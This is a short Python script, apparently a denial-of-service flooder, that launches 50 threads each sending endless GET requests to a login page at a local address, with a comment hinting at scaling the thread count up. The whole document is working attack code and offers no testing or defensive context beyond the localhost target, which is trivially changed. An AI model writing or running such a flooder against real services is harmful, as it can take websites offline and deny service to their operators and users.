import requests
import threading

TARGET = "http://127.0.0.1:5000/login"

def attack():
    while True:
        try:
            requests.get(TARGET)
        except:
            print("Server might be down")

threads = []

for i in range(50):  # start with 50
    t = threading.Thread(target=attack)
    t.start()
    threads.append(t)